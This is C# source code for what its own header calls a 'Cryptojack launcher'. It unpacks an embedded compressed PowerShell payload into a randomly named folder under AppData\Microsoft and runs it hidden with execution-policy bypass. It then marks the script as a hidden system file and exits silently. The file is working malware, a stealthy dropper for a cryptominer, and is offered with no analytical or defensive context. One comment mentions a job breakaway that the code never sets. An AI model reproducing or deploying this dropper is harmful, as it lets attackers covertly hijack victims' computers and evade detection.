// Cryptojack launcher - compiles to a single executable with csc.exe
// The payload is DEFLATE-compressed and attached as a managed resource, so the
// generated C# source stays tiny (csc chokes past ~16k of string literals with
// "No logical space left to create more user strings").
using System;
using System.IO;
using System.IO.Compression;
using System.Text;
using System.Diagnostics;
using System.Reflection;

class Launcher
{
    static string Rand(int n)
    {
        var sb = new StringBuilder();
        var r = new Random(Guid.NewGuid().GetHashCode());
        const string cs = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        for (int i = 0; i < n; i++) sb.Append(cs[r.Next(cs.Length)]);
        return sb.ToString();
    }

    static byte[] LoadPayload()
    {
        var asm = Assembly.GetExecutingAssembly();
        string name = null;
        foreach (var s in asm.GetManifestResourceNames())
            if (s.IndexOf("payload.bin", StringComparison.OrdinalIgnoreCase) >= 0) { name = s; break; }
        if (name == null) return null;
        using (var raw = asm.GetManifestResourceStream(name))
        using (var ms = new MemoryStream())
        {
            if (name.EndsWith(".gz"))
            {
                using (var gz = new DeflateStream(raw, CompressionMode.Decompress))
                    gz.CopyTo(ms);
            }
            else { raw.CopyTo(ms); }
            return ms.ToArray();
        }
    }

    static void Main(string[] args)
    {
        try
        {
            var bytes = LoadPayload();
            if (bytes == null || bytes.Length == 0) { Environment.Exit(1); }

            string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                                      "Microsoft", Rand(10));
            Directory.CreateDirectory(dir);
            string ps1 = Path.Combine(dir, Rand(7) + ".ps1");
            File.WriteAllText(ps1, Encoding.UTF8.GetString(bytes), Encoding.UTF8);

            string ps = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows),
                                     "System32\\WindowsPowerShell\\v1.0\\powershell.exe");
            var psi = new ProcessStartInfo(ps);
            psi.Arguments = "-w hidden -nop -ep bypass -f \"" + ps1 + "\" -Mode install";
            // The EXE exits immediately after spawning. Without a breakaway the child sits
// in the caller's job object and is killed mid-install when the parent dies.
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            Process.Start(psi);
            try { File.SetAttributes(ps1, FileAttributes.Hidden | FileAttributes.System); } catch {}
            // give the child time to get past its own startup before we vanish
            System.Threading.Thread.Sleep(2500);
        }
        catch {}
        Environment.Exit(0);
    }
}
